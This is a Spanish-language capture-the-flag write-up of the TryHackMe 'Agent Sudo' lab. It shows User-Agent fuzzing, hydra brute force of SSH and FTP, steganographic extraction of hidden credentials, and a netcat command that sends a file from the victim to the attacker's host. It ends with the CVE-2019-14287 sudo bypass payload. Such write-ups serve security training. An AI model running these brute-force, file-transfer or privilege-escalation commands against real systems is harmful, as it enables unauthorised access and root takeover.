---
title: "Agent Sudo TryHackMe"
date: 2026-12-28 17:29:39 +0100
categories: [CTF, TryHackMe]
tags: [easy, eJPTv2, steganography, bruteforce, privilege-escalation, sudo]
image:
  path: /assets/img/posts/2026-12-28-agent-sudo/00-tryhackme.webp
  alt: Banner
---

- - -

## Introducción

**Agent Sudo** es una máquina de dificultad *Easy* de TryHackMe centrada en reconocimiento web mediante fuzzing de cabeceras HTTP, esteganografía en imágenes (metadatos, archivos embebidos y contenido oculto protegido con contraseña) y una escalada de privilegios clásica explotando una configuración insegura de `sudo` (CVE-2019-14287). Es un buen laboratorio para practicar la correlación de pistas dispersas entre varios servicios (HTTP, FTP, SSH) antes de llegar a la intrusión real.

## Fase de Reconocimiento

- - -

Para empezar con el laboratorio vamos a ver si la máquina está activa lanzándole un ping.

```bash
ping -c 1 10.129.179.150
```

![Reconocimiento](/assets/img/posts/2026-12-28-agent-sudo/01-reconocimiento.png){: width="400" }

Efectivamente está activa y podemos intuir por el TTL que estamos ante una máquina Linux (TTL ≈ 64 → Linux, TTL ≈ 128 → Windows).

```bash
nmap -p- --open -sS --min-rate 5000 -n -Pn -vvv 10.129.179.150 -oN allPorts
```

```bash
nmap -p21,22,80 -sCV 10.129.179.150 -oN targeted
```

![Reconocimiento](/assets/img/posts/2026-12-28-agent-sudo/02-reconocimiento.png){: width="700" }

Tras el escaneo de puertos encontramos los servicios *FTP*, *SSH* y *HTTP* expuestos en la máquina víctima.

## Enumeración

- - -

### Servicio HTTP

![Servicio HTTP](/assets/img/posts/2026-12-28-agent-sudo/03-servicio-http.png){: width="500" }

Al acceder al sitio web nos encontramos con un mensaje que nos indica que debemos usar nuestro "codename" y pasarlo en la cabecera *User-Agent* para acceder al contenido. Si nos fijamos, el mensaje está firmado por "Agent R", así que la primera hipótesis razonable es que existen más agentes identificados por letras del abecedario. Para comprobarlo, podemos generar un diccionario con las letras del abecedario y hacer fuzzing de la cabecera *User-Agent* contra el servidor.

Para crear el diccionario podemos ejecutar este comando de `bash`:

```bash
printf '%s\n' {A..Z} > abecedarioUpper.txt
```

> El comando `printf '%s\n' {A..Z}` utiliza la **expansión de llaves (Brace Expansion)** de Bash para generar automáticamente la secuencia de letras de la A a la Z. `printf` imprime cada letra en una línea diferente (`%s\n`).
{: .prompt-info }

> **Diccionario del abecedario con SecLists**
>
> Otra forma de crear un diccionario con las letras del abecedario es aprovechar el archivo *char.txt* que incluye SecLists y pasar su contenido a mayúsculas:
>
> ```bash
> locate char.txt
> ```
>
> ![Servicio HTTP](/assets/img/posts/2026-12-28-agent-sudo/04-servicio-http.png){: width="400" }
>
> El inconveniente es que las letras vienen en minúscula y nosotros las necesitamos en mayúscula, así que podemos usar la herramienta `tr` para sustituirlas.
>
> ```bash
> cat /usr/share/SecLists-master/Fuzzing/char.txt | tr a-z A-Z > abecedarioUpper.txt
> ```
>
> ![Servicio HTTP](/assets/img/posts/2026-12-28-agent-sudo/05-servicio-http.png){: width="500" }
>
> De esta forma obtenemos un diccionario con las letras del abecedario en mayúsculas.
{: .prompt-info }

Una vez tengamos el diccionario, vamos a pasarlo en la cabecera "User-Agent" probando cada codename con `wfuzz`.

```bash
wfuzz -c --hc=200 -t 200 -w abecedarioUpper.txt -H "User-Agent: FUZZ" http://10.129.179.150
```

![Servicio HTTP](/assets/img/posts/2026-12-28-agent-sudo/06-servicio-http.png){: width="600" }

Vemos que con la letra "C" obtenemos un código de estado *302*, que corresponde a una redirección. Para obtener más información podemos repetir la petición con `curl`:

```bash
curl -i -X GET http://10.129.179.150 -H "User-Agent: C"

# -i ; muestra las cabeceras HTTP de la respuesta
```

![Servicio HTTP](/assets/img/posts/2026-12-28-agent-sudo/07-servicio-http.png){: width="400" }

Efectivamente nos redirige. Para que `curl` siga la redirección automáticamente podemos usar el parámetro `-L`:

```bash
curl -i -L -X GET http://10.129.179.150 -H "User-Agent: C"
```

![Servicio HTTP](/assets/img/posts/2026-12-28-agent-sudo/08-servicio-http.png){: width="1000" }

De esta forma encontramos el archivo `agent_C_attention.php`, dirigido al usuario "chris". Además, descubrimos que existe otro agente, "J", y que la contraseña de "chris" es débil. Dado que tenemos dos servicios expuestos a los que podríamos atacar la cuenta de chris (SSH y FTP), seguimos por ahí.

## Explotación

- - -

### Ataque de fuerza bruta a servicio SSH

Empezamos por el servicio *SSH*, al ser el más crítico al que podríamos obtener acceso.

```bash
hydra -l chris -P /usr/share/wordlists/rockyou.txt ssh://10.129.179.150
```

Mientras tanto, en paralelo podemos lanzar también el ataque de fuerza bruta al servicio *FTP*, para aprovechar el tiempo. Por este vector (SSH) finalmente no encontramos ninguna credencial válida para el usuario "chris".

### Ataque de fuerza bruta a servicio FTP

```bash
hydra -l chris -P /usr/share/wordlists/rockyou.txt ftp://10.129.179.150
```

![Ataque de fuerza bruta a servicio FTP](/assets/img/posts/2026-12-28-agent-sudo/09-ataque-de-fuerza-bruta-a.png){: width="900" }

Pasados unos minutos, para este servicio sí encontramos credenciales válidas, así que podemos acceder y enumerar su contenido.

```bash
ftp 10.129.179.150
```

![Ataque de fuerza bruta a servicio FTP](/assets/img/posts/2026-12-28-agent-sudo/10-ataque-de-fuerza-bruta-a.png){: width="500" }

Encontramos una nota dirigida al agente J del que nos hablaron antes, junto a varias imágenes.

![Ataque de fuerza bruta a servicio FTP](/assets/img/posts/2026-12-28-agent-sudo/11-ataque-de-fuerza-bruta-a.png)

En la nota le comunican al agente J que sus credenciales están almacenadas en las imágenes que encontramos en los recursos compartidos del servicio FTP. Todo apunta a que vamos a tener que aplicar técnicas de **esteganografía** para hallar la información oculta en esas imágenes.

### Esteganografía en imágenes (PNG y JPG)

Para ello nos bajamos las imágenes a nuestra máquina atacante de la misma forma que la nota, y una vez las tengamos podemos empezar a examinarlas. En mi caso me apoyé en el recurso web [HackTricks](https://hacktricks.wiki/), en concreto en el apartado de [Stego](https://hacktricks.wiki/stego/).

- *cutie.png*

#### Examinación de metadatos y strings imprimibles

```bash
exiftool cutie.png
```

![Examinación de metadatos y strings imprimibles](/assets/img/posts/2026-12-28-agent-sudo/12-examinacion-de-metadatos-y-strings.png){: width="600" }

Al echar un ojo a sus metadatos vemos que la imagen "cutie.png" tiene datos en varios campos. Para extraerlos podemos usar el parámetro `-b`, tal y como nos indica la herramienta.

```bash
exiftool -b cutie.png
```

![Examinación de metadatos y strings imprimibles](/assets/img/posts/2026-12-28-agent-sudo/13-examinacion-de-metadatos-y-strings.png)

Al extraerlo con `exiftool` vemos que no son caracteres interpretables, así que podemos tratar de sacar más información de esos datos utilizando `binwalk`. Esta herramienta escanea archivos en busca de firmas de formatos conocidos (cabeceras, pies y estructuras internas) para detectar si hay datos incrustados o concatenados dentro de otro archivo.

#### Examinación de archivos incrustados y datos adjuntos

```bash
binwalk cutie.png
```

![Examinación de archivos incrustados y datos adjuntos](/assets/img/posts/2026-12-28-agent-sudo/14-examinacion-de-archivos-incrustados-y.png){: width="900" }

De esta forma vemos que la imagen contiene un archivo ZIP embebido y cifrado, es decir, protegido con contraseña. Podemos tratar de extraerlo con el parámetro `-e` de esta misma herramienta:

```bash
binwalk --run-as=root -e cutie.png
```

![Examinación de archivos incrustados y datos adjuntos](/assets/img/posts/2026-12-28-agent-sudo/15-examinacion-de-archivos-incrustados-y.png){: width="900" }

No conseguimos extraer el ZIP de esta forma, así que lo haremos manualmente con la herramienta `dd`.

#### Extracción manual del archivo ZIP incrustado

Gracias a `binwalk` sabemos el byte donde empieza el archivo comprimido embebido en la imagen (lo llamaremos *offset*), así que podemos "recortarlo" y volcarlo en nuestro sistema como un ZIP normal.

```bash
dd if=cutie.png of=file.zip bs=1 skip=34562
```

![Extracción manual del archivo ZIP incrustado](/assets/img/posts/2026-12-28-agent-sudo/16-extraccion-manual-del-archivo-zip.png){: width="600" }

Con el archivo ya extraído, queda crackear la contraseña. Para ello extraeremos el hash y le aplicaremos fuerza bruta con `john`.

```bash
zip2john file.zip > hash
```

![Extracción manual del archivo ZIP incrustado](/assets/img/posts/2026-12-28-agent-sudo/17-extraccion-manual-del-archivo-zip.png)

```bash
john -w:/usr/share/wordlists/rockyou.txt hash
```

![Extracción manual del archivo ZIP incrustado](/assets/img/posts/2026-12-28-agent-sudo/18-extraccion-manual-del-archivo-zip.png){: width="700" }

Con la contraseña obtenida, podemos descomprimir el ZIP y acceder al contenido del archivo `To_agentR.txt`.

![Extracción manual del archivo ZIP incrustado](/assets/img/posts/2026-12-28-agent-sudo/19-extraccion-manual-del-archivo-zip.png){: width="450" }

Encontramos lo que parece una credencial para el único usuario válido que conocemos, chris. Pero si probamos a conectarnos por SSH con ella, obtenemos un error, así que debemos sospechar que se trata de algún tipo de *hash* o *encoding*.

Podemos usar `hash-identifier` para comprobar si es algún tipo de hash:

![Extracción manual del archivo ZIP incrustado](/assets/img/posts/2026-12-28-agent-sudo/20-extraccion-manual-del-archivo-zip.png){: width="500" }

No es el caso. Si en su lugar utilizamos `cyberchef`, descubrimos lo siguiente:

![Extracción manual del archivo ZIP incrustado](/assets/img/posts/2026-12-28-agent-sudo/21-extraccion-manual-del-archivo-zip.png){: width="1000" }

Es una cadena en *base64* que, decodificada, da como resultado "Area51", lo cual encaja mucho mejor como credencial dado el contexto de la máquina. Con esto, probamos de nuevo a conectarnos por SSH con el usuario chris.

```bash
ssh chris@10.129.179.150
```

Credencial incorrecta de nuevo.

Nos queda otra imagen por analizar, por si contiene algo oculto. Esta vez se trata de un archivo JPG, lo cual condiciona qué herramientas podemos usar.

- *cutie-alien.jpg*

#### Examinación de metadatos

```bash
exiftool cutie-alien.jpg
```

![Examinación de metadatos](/assets/img/posts/2026-12-28-agent-sudo/22-examinacion-de-metadatos.png){: width="400" }

#### Examinación de archivos incrustados y datos adjuntos

```bash
binwalk cutie-alien.jpg
```

![Examinación de archivos incrustados y datos adjuntos](/assets/img/posts/2026-12-28-agent-sudo/23-examinacion-de-archivos-incrustados-y.png){: width="500" }

En principio no parece haber nada oculto, ya que ni en los metadatos ni en las firmas conocidas encontramos información relevante.

#### Incrustación protegida con contraseña

Una última comprobación que podemos hacer es ver si tiene algo oculto utilizando `steghide`. Para comprobar si la imagen es compatible con la herramienta:

```bash
steghide info cutie-alien.jpg
```

![Incrustación protegida con contraseña](/assets/img/posts/2026-12-28-agent-sudo/24-incrustacion-protegida-con-contrasena.png){: width="500" }

Nos pide una contraseña, lo que confirma que sí hay algo oculto. En este punto probamos todas las credenciales que tenemos, aunque todo apunta a que la correcta será "Area51".

![Incrustación protegida con contraseña](/assets/img/posts/2026-12-28-agent-sudo/25-incrustacion-protegida-con-contrasena.png){: width="500" }

Y efectivamente, con esa credencial descubrimos que el JPG oculta el archivo `message.txt`. Podemos extraerlo así:

```bash
steghide extract -sf cutie-alien.jpg
```

![Incrustación protegida con contraseña](/assets/img/posts/2026-12-28-agent-sudo/26-incrustacion-protegida-con-contrasena.png){: width="600" }

De este mensaje sacamos la información clave para la intrusión: el nombre real del agente J, que es James, y su contraseña del sistema, "hackerrules!". Con esto ya podemos conectarnos por SSH a la máquina víctima.

```bash
ssh james@10.129.179.150
```

## Escalada de privilegios

- - -

### Enumeración local

```bash
grep 'sh$' /etc/passwd
```

![Enumeración local](/assets/img/posts/2026-12-28-agent-sudo/27-enumeracion-local.png){: width="400" }

```bash
find / -perm -4000 -ls 2>/dev/null | grep -vE 'lib|snap'
```

![Enumeración local](/assets/img/posts/2026-12-28-agent-sudo/28-enumeracion-local.png){: width="700" }

```bash
sudo -l
```

![Enumeración local](/assets/img/posts/2026-12-28-agent-sudo/29-enumeracion-local.png){: width="900" }

En los permisos sudo de james vemos que puede ejecutar `bash` como cualquier usuario excepto root. Como ya sabemos que existe el usuario chris a nivel de sistema, todo apunta a que debemos hacer *user pivoting* hacia él.

```bash
sudo -u chris /bin/bash
```

Tras echar un vistazo a su directorio home, encontramos la flag y otra imagen que podemos traer a nuestra máquina atacante para examinarla.

#### Traspaso de archivos con netcat

En mi caso, la traspasaré utilizando `netcat`:

```bash
# en la máquina víctima

nc 192.168.173.129 443 < Alien_autospy.jpg
```

```bash
# en nuestra máquina atacante

nc -nlvp 443 > Alien_autopsy.jpg
```

![Traspaso de archivos con netcat](/assets/img/posts/2026-12-28-agent-sudo/30-traspaso-de-archivos-con-netcat.png){: width="400" }

Una vez recibida, podemos repetir el reconocimiento de esteganografía como antes, pero adelanto que es un *rabbit hole* y no tiene nada que ver con la escalada de privilegios. Volvamos a echar un vistazo a los privilegios sudo del usuario james:

![Traspaso de archivos con netcat](/assets/img/posts/2026-12-28-agent-sudo/31-traspaso-de-archivos-con-netcat.png){: width="800" }

La configuración `(ALL, !root) /bin/bash` debería llamarnos la atención, así que podemos buscar información sobre ella.

### Sudo 1.8.27 - CVE-2019-14287

![Sudo 1.8.27 - CVE-2019-14287](/assets/img/posts/2026-12-28-agent-sudo/32-sudo-1827---cve-2019-14287.png){: width="600" }

La primera entrada que encontramos ya es un exploit para esa configuración del binario `sudo`. Podemos consultarlo más cómodamente desde consola:

```bash
searchsploit sudo 1.8.27 - Security Bypass
```

![Sudo 1.8.27 - CVE-2019-14287](/assets/img/posts/2026-12-28-agent-sudo/33-sudo-1827---cve-2019-14287.png)

```bash
searchsploit -x linux/local/47502.py | cat -l python
```

![Sudo 1.8.27 - CVE-2019-14287](/assets/img/posts/2026-12-28-agent-sudo/34-sudo-1827---cve-2019-14287.png){: width="200" }

![Sudo 1.8.27 - CVE-2019-14287](/assets/img/posts/2026-12-28-agent-sudo/35-sudo-1827---cve-2019-14287.png){: width="900" }

Al examinar el exploit vemos que el payload que utiliza para escalar privilegios es:

```bash
sudo -u#-1 /bin/bash
```

> **Explicación del exploit**
>
> El fallo reside en que `sudo` no valida bien el *UID* al pasar `-u#-1`: al convertir el valor, el identificador resultante equivale a 0 (root), y el `#` hace que se trate como *ID* numérico en lugar de buscar un nombre de usuario.
> Al ejecutarlo desde la sesión de `james`, se abre una shell interactiva y `whoami` confirma que estamos operando como `root`.
{: .prompt-info }

Vamos a probarlo:

![Sudo 1.8.27 - CVE-2019-14287](/assets/img/posts/2026-12-28-agent-sudo/36-sudo-1827---cve-2019-14287.png)

Y efectivamente, de esta forma logramos escalar privilegios en la máquina víctima.

![Sudo 1.8.27 - CVE-2019-14287](/assets/img/posts/2026-12-28-agent-sudo/37-sudo-1827---cve-2019-14287.png){: width="800" }

Con esto damos por completada la máquina **Agent Sudo** de TryHackMe.
